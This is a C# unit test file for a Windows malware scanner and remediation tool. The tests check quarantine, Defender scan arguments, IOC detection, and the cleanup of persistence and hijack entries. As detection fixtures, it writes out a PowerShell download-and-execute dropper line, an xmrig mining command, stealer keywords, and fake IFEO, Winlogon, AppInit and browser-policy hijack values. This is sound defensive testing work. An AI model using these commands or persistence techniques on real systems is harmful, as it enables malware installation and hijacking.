using System.Buffers.Binary;
using System.Security.Cryptography;
using System.Text;
using Fosheptic.Scanner.Analysis;
using Fosheptic.Scanner.SystemTools;

namespace Fosheptic.Tests;

public sealed class SecurityRemediationTests
{
    [Fact]
    public void Quarantine_vault_round_trip_restores_exact_bytes_and_protects_os_files()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"fosh-quarantine-{Guid.NewGuid():N}");
        var vaultDir = Path.Combine(tempRoot, "vault");
        var workDir = Path.Combine(tempRoot, "work");
        Directory.CreateDirectory(workDir);

        try
        {
            var svc = new DefenderAndQuarantineService(quarantineRoot: vaultDir);
            var samplePath = Path.Combine(workDir, "suspect-dropper.bin");
            var originalPayload = Encoding.UTF8.GetBytes("MZ-TEST-PAYLOAD-0123456789-ABCDEF");
            var expectedSha = Convert.ToHexString(SHA256.HashData(originalPayload)).ToLowerInvariant();
            File.WriteAllBytes(samplePath, originalPayload);

            var qRes = svc.QuarantineFile(samplePath, "Unit test quarantine");
            Assert.True(qRes.Success, qRes.Message);
            Assert.NotNull(qRes.Entry);
            Assert.False(File.Exists(samplePath));
            Assert.Equal(expectedSha, qRes.Entry!.Sha256);

            var vaultFile = Path.Combine(vaultDir, qRes.Entry.VaultFileName);
            Assert.True(File.Exists(vaultFile));
            var storedBytes = File.ReadAllBytes(vaultFile);
            Assert.StartsWith("FSHQ1", Encoding.ASCII.GetString(storedBytes, 0, 5));
            Assert.DoesNotContain("MZ-TEST-PAYLOAD", Encoding.ASCII.GetString(storedBytes));

            var listed = svc.ListQuarantined();
            Assert.Single(listed);
            Assert.Equal(qRes.Entry.Id, listed[0].Id);

            // Restore round-trip
            var rRes = svc.RestoreFile(qRes.Entry.Id);
            Assert.True(rRes.Success, rRes.Message);
            Assert.True(File.Exists(samplePath));
            Assert.Equal(originalPayload, File.ReadAllBytes(samplePath));
            Assert.False(File.Exists(vaultFile));
            Assert.Empty(svc.ListQuarantined());

            // Quarantine again and permanently delete
            var qRes2 = svc.QuarantineFile(samplePath, "Delete test");
            Assert.True(qRes2.Success);
            var dRes = svc.DeleteQuarantined(qRes2.Entry!.Id);
            Assert.True(dRes.Success, dRes.Message);
            Assert.Empty(svc.ListQuarantined());
            Assert.False(File.Exists(Path.Combine(vaultDir, qRes2.Entry.VaultFileName)));

            // Protected OS file must be rejected
            var systemNotepad = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "notepad.exe");
            var blocked = svc.QuarantineFile(systemNotepad, "Should block");
            Assert.False(blocked.Success);
            Assert.Contains("Protected Windows OS", blocked.Message, StringComparison.OrdinalIgnoreCase);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public void Defender_service_discovers_newest_mpcmdrun_builds_safe_args_and_classifies_exclusions()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"fosh-def-{Guid.NewGuid():N}");
        try
        {
            var oldDir = Path.Combine(tempRoot, "Platform", "4.18.2301.6-0");
            var newDir = Path.Combine(tempRoot, "Platform", "4.18.24090.11-0");
            Directory.CreateDirectory(oldDir);
            Directory.CreateDirectory(newDir);

            var oldExe = Path.Combine(oldDir, "MpCmdRun.exe");
            var newExe = Path.Combine(newDir, "MpCmdRun.exe");
            File.WriteAllText(oldExe, "old");
            File.WriteAllText(newExe, "new");

            var svc = new DefenderAndQuarantineService(
                quarantineRoot: Path.Combine(tempRoot, "q"),
                defenderPlatformRoot: Path.Combine(tempRoot, "Platform"));

            var discovered = svc.FindMpCmdRunPath();
            Assert.Equal(newExe, discovered);

            var quickPsi = svc.BuildMpCmdRunScanStartInfo(DefenderScanKind.Quick);
            Assert.NotNull(quickPsi);
            Assert.False(quickPsi!.UseShellExecute);
            Assert.Equal(["-Scan", "-ScanType", "1"], quickPsi.ArgumentList);

            var customTarget = Path.Combine(tempRoot, "sample.exe");
            var customPsi = svc.BuildMpCmdRunScanStartInfo(DefenderScanKind.Custom, customTarget);
            Assert.NotNull(customPsi);
            Assert.Equal(["-Scan", "-ScanType", "3", "-File", Path.GetFullPath(customTarget)], customPsi!.ArgumentList);

            var sigPsi = svc.BuildSignatureUpdateStartInfo();
            Assert.NotNull(sigPsi);
            Assert.Equal(["-SignatureUpdate"], sigPsi!.ArgumentList);

            Assert.True(DefenderAndQuarantineService.ClassifyExclusion("Paths", @"C:\Users\demo\AppData\Local\Temp").IsSuspicious);
            Assert.True(DefenderAndQuarantineService.ClassifyExclusion("Extensions", ".exe").IsSuspicious);
            Assert.True(DefenderAndQuarantineService.ClassifyExclusion("Processes", "powershell.exe").IsSuspicious);
            Assert.False(DefenderAndQuarantineService.ClassifyExclusion("Paths", @"D:\Projects\MySafeApp").IsSuspicious);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    [Fact]
    public void OfflineIocScanner_matches_threat_categories_and_skips_verified_microsoft_os_binaries()
    {
        // Stealer
        var stealerText = "Reading Local State and Login Data with encrypted_key via CryptUnprotectData";
        var stealerRes = OfflineIocScanner.ScanText(stealerText, "stealer.ps1");
        Assert.True(stealerRes.HasDetections);
        Assert.Contains(stealerRes.Matches, m => m.Category == "stealer");

        // RAT
        var ratBytes = Encoding.Unicode.GetBytes("AsyncClient\0\0connecting to C2");
        var ratRes = OfflineIocScanner.ScanBytes(ratBytes, "rat.exe");
        Assert.True(ratRes.HasDetections);
        Assert.Contains(ratRes.Matches, m => m.Category == "rat");

        // Miner
        var minerText = "xmrig.exe -o stratum+tcp://pool.supportxmr.com:3333 --donate-level=1";
        var minerRes = OfflineIocScanner.ScanText(minerText, "miner.bat");
        Assert.True(minerRes.HasDetections);
        Assert.Contains(minerRes.Matches, m => m.Category == "miner");

        // Obfuscated script dropper
        var dropperText = "powershell.exe -EncodedCommand SQBFAFgA -w hidden; (New-Object Net.WebClient).DownloadString('http://x'); [System.Convert]::FromBase64String('AA==') | Invoke-Expression";
        var dropperRes = OfflineIocScanner.ScanText(dropperText, "dropper.cmd");
        Assert.True(dropperRes.HasDetections);
        Assert.Contains(dropperRes.Matches, m => m.Category == "dropper");

        // Benign text -> 0 false positives
        var benignRes = OfflineIocScanner.ScanText("Hello world, this is a normal application configuration file.");
        Assert.False(benignRes.HasDetections);

        // Verified Microsoft OS binary -> skipped with 0 false positives
        var cmdExe = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "cmd.exe");
        if (File.Exists(cmdExe))
        {
            var osRes = OfflineIocScanner.ScanFile(cmdExe);
            Assert.True(osRes.SkippedTrustedMicrosoftOs);
            Assert.False(osRes.HasDetections);
            Assert.Equal(0, osRes.BytesScanned);
        }
    }

    [Fact]
    public void PersistenceAndHijackCleaner_detects_and_restores_ifeo_winlogon_appinit_policies_and_shortcuts()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"fosh-persist-{Guid.NewGuid():N}");
        var backupDir = Path.Combine(tempRoot, "backups");
        var shortcutDir = Path.Combine(tempRoot, "shortcuts");
        Directory.CreateDirectory(shortcutDir);

        try
        {
            var fakeReg = new InMemoryPersistenceRegistryStore();
            fakeReg.SetString(true, $@"{PersistenceAndHijackCleaner.IfeoSubKey}\sethc.exe", "Debugger", @"C:\Temp\evil.exe");
            fakeReg.SetString(true, $@"{PersistenceAndHijackCleaner.SilentProcessExitSubKey}\notepad.exe", "MonitorProcess", @"C:\Temp\payload.exe");
            fakeReg.SetDword(true, $@"{PersistenceAndHijackCleaner.SilentProcessExitSubKey}\notepad.exe", "ReportingMode", 1);

            fakeReg.SetString(true, PersistenceAndHijackCleaner.WinlogonSubKey, "Shell", "explorer.exe, evil.exe");
            fakeReg.SetString(true, PersistenceAndHijackCleaner.WinlogonSubKey, "Userinit", @"C:\Windows\system32\userinit.exe, C:\Temp\persist.exe");
            fakeReg.SetString(true, PersistenceAndHijackCleaner.AppInitSubKey, "AppInit_DLLs", @"C:\Temp\hook.dll");
            fakeReg.SetDword(true, PersistenceAndHijackCleaner.AppInitSubKey, "LoadAppInit_DLLs", 1);
            fakeReg.SetString(false, @"SOFTWARE\Policies\Google\Chrome", "ProxyServer", "127.0.0.1:8888");
            fakeReg.SetString(true, @"SOFTWARE\Policies\Microsoft\Edge\ExtensionInstallForcelist", "1", "badext;https://evil.invalid");

            // Synthetic .lnk with Chrome target + --load-extension argument
            var lnkPath = Path.Combine(shortcutDir, "Google Chrome.lnk");
            File.WriteAllBytes(lnkPath, BuildMinimalLnkWithArgs(
                @"C:\Program Files\Google\Chrome\Application\chrome.exe",
                @"--load-extension=C:\Temp\rogue-ext --proxy-server=http://127.0.0.1:9090"));

            var cleaner = new PersistenceAndHijackCleaner(fakeReg, backupDir);
            var report = cleaner.ScanAll([shortcutDir]);

            Assert.Equal(2, report.IfeoHijacks.Count);
            Assert.Equal(2, report.WinlogonHijacks.Count);
            Assert.Single(report.AppInitDlls);
            Assert.Equal(2, report.BrowserPolicyHijacks.Count);
            Assert.Single(report.BrowserShortcutHijacks);
            Assert.Equal("Chrome", report.BrowserShortcutHijacks[0].BrowserName);
            Assert.Contains("--load-extension", report.BrowserShortcutHijacks[0].DetectedFlags);
            Assert.Contains("--proxy-server", report.BrowserShortcutHijacks[0].DetectedFlags);

            // Clean IFEO
            var ifeoClean = cleaner.CleanIfeoHijacks(report.IfeoHijacks);
            Assert.True(ifeoClean.Success);
            Assert.Equal(2, ifeoClean.RestoredCount);
            Assert.True(File.Exists(ifeoClean.BackupPath));
            Assert.Empty(cleaner.DetectIfeoHijacks());

            // 1-click default restore for Winlogon, AppInit, Policies
            var restore = cleaner.RestoreWinlogonAndAppInitDefaults();
            Assert.True(restore.Success);
            Assert.True(File.Exists(restore.BackupPath));
            Assert.Equal("explorer.exe", fakeReg.ReadString(true, PersistenceAndHijackCleaner.WinlogonSubKey, "Shell"));
            Assert.Equal(PersistenceAndHijackCleaner.DefaultWinlogonUserinit, fakeReg.ReadString(true, PersistenceAndHijackCleaner.WinlogonSubKey, "Userinit"));
            Assert.Equal(string.Empty, fakeReg.ReadString(true, PersistenceAndHijackCleaner.AppInitSubKey, "AppInit_DLLs"));
            Assert.Equal(0, fakeReg.ReadDword(true, PersistenceAndHijackCleaner.AppInitSubKey, "LoadAppInit_DLLs"));
            Assert.Empty(cleaner.DetectWinlogonHijacks());
            Assert.Empty(cleaner.DetectAppInitDlls());
            Assert.Empty(cleaner.DetectBrowserPolicyHijacks());

            // Benign browser shortcut should not be flagged
            Assert.Null(PersistenceAndHijackCleaner.InspectBrowserShortcutArguments(
                @"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe",
                "--profile-directory=\"Default\""));

            // WMI classification check
            Assert.False(PersistenceAndHijackCleaner.ClassifyWmiSubscription("__EventConsumer", "SCM Event Log Consumer", "", "").IsSuspicious);
            Assert.True(PersistenceAndHijackCleaner.ClassifyWmiSubscription("CommandLineEventConsumer", "Updater", "", "powershell.exe -enc AAAA").IsSuspicious);
        }
        finally
        {
            try { Directory.Delete(tempRoot, recursive: true); } catch { }
        }
    }

    private static byte[] BuildMinimalLnkWithArgs(string targetPath, string arguments)
    {
        const uint HasLinkInfo = 0x02;
        const uint HasArguments = 0x20;
        const uint IsUnicode = 0x80;

        using var ms = new MemoryStream();
        var header = new byte[76];
        BinaryPrimitives.WriteUInt32LittleEndian(header.AsSpan(0, 4), 0x4C);
        BinaryPrimitives.WriteUInt32LittleEndian(header.AsSpan(0x14, 4), HasLinkInfo | HasArguments | IsUnicode);
        ms.Write(header);

        // Minimal LinkInfo (headerSize=36, VolumeIDAndLocalBasePath=1, LocalBasePathOffsetUnicode=36)
        var targetUtf16Null = Encoding.Unicode.GetBytes(targetPath + "\0");
        var linkInfoHeaderSize = 36;
        var linkInfoSize = linkInfoHeaderSize + targetUtf16Null.Length;
        var linkInfo = new byte[linkInfoHeaderSize];
        BinaryPrimitives.WriteUInt32LittleEndian(linkInfo.AsSpan(0, 4), (uint)linkInfoSize);
        BinaryPrimitives.WriteUInt32LittleEndian(linkInfo.AsSpan(4, 4), (uint)linkInfoHeaderSize);
        BinaryPrimitives.WriteUInt32LittleEndian(linkInfo.AsSpan(8, 4), 0x01); // VolumeIDAndLocalBasePath
        BinaryPrimitives.WriteUInt32LittleEndian(linkInfo.AsSpan(28, 4), (uint)linkInfoHeaderSize); // LocalBasePathOffsetUnicode
        ms.Write(linkInfo);
        ms.Write(targetUtf16Null);

        // StringData: COMMAND_LINE_ARGUMENTS
        Span<byte> lenBuf = stackalloc byte[2];
        BinaryPrimitives.WriteUInt16LittleEndian(lenBuf, (ushort)arguments.Length);
        ms.Write(lenBuf);
        ms.Write(Encoding.Unicode.GetBytes(arguments));
        return ms.ToArray();
    }

    private sealed class InMemoryPersistenceRegistryStore : IPersistenceRegistryStore
    {
        private readonly Dictionary<(bool LocalMachine, string SubKey), Dictionary<string, object>> _store = new();

        public void SetString(bool localMachine, string subKeyPath, string valueName, string value)
        {
            GetOrCreate(localMachine, subKeyPath)[valueName] = value;
        }

        public void SetDword(bool localMachine, string subKeyPath, string valueName, int value)
        {
            GetOrCreate(localMachine, subKeyPath)[valueName] = value;
        }

        private Dictionary<string, object> GetOrCreate(bool localMachine, string subKeyPath)
        {
            var key = (localMachine, subKeyPath.ToLowerInvariant());
            if (!_store.TryGetValue(key, out var dict))
            {
                dict = new Dictionary<string, object>(StringComparer.OrdinalIgnoreCase);
                _store[key] = dict;
            }
            return dict;
        }

        public IReadOnlyList<string> GetSubKeyNames(bool localMachine, string subKeyPath)
        {
            var prefix = subKeyPath.ToLowerInvariant() + "\\";
            return _store.Keys
                .Where(k => k.LocalMachine == localMachine && k.SubKey.StartsWith(prefix, StringComparison.Ordinal))
                .Select(k => k.SubKey[prefix.Length..])
                .Where(rest => !rest.Contains('\\'))
                .Distinct(StringComparer.OrdinalIgnoreCase)
                .ToList();
        }

        public IReadOnlyList<string> GetValueNames(bool localMachine, string subKeyPath)
        {
            return _store.TryGetValue((localMachine, subKeyPath.ToLowerInvariant()), out var dict)
                ? dict.Keys.ToList()
                : [];
        }

        public string? ReadString(bool localMachine, string subKeyPath, string valueName)
        {
            return _store.TryGetValue((localMachine, subKeyPath.ToLowerInvariant()), out var dict) &&
                   dict.TryGetValue(valueName, out var val)
                ? val?.ToString()
                : null;
        }

        public int? ReadDword(bool localMachine, string subKeyPath, string valueName)
        {
            if (_store.TryGetValue((localMachine, subKeyPath.ToLowerInvariant()), out var dict) &&
                dict.TryGetValue(valueName, out var val))
            {
                return Convert.ToInt32(val);
            }
            return null;
        }

        public bool TrySetString(bool localMachine, string subKeyPath, string valueName, string value, out string? error)
        {
            error = null;
            SetString(localMachine, subKeyPath, valueName, value);
            return true;
        }

        public bool TrySetDword(bool localMachine, string subKeyPath, string valueName, int value, out string? error)
        {
            error = null;
            SetDword(localMachine, subKeyPath, valueName, value);
            return true;
        }

        public bool TryDeleteValue(bool localMachine, string subKeyPath, string valueName, out string? error)
        {
            error = null;
            if (_store.TryGetValue((localMachine, subKeyPath.ToLowerInvariant()), out var dict))
                dict.Remove(valueName);
            return true;
        }
    }
}
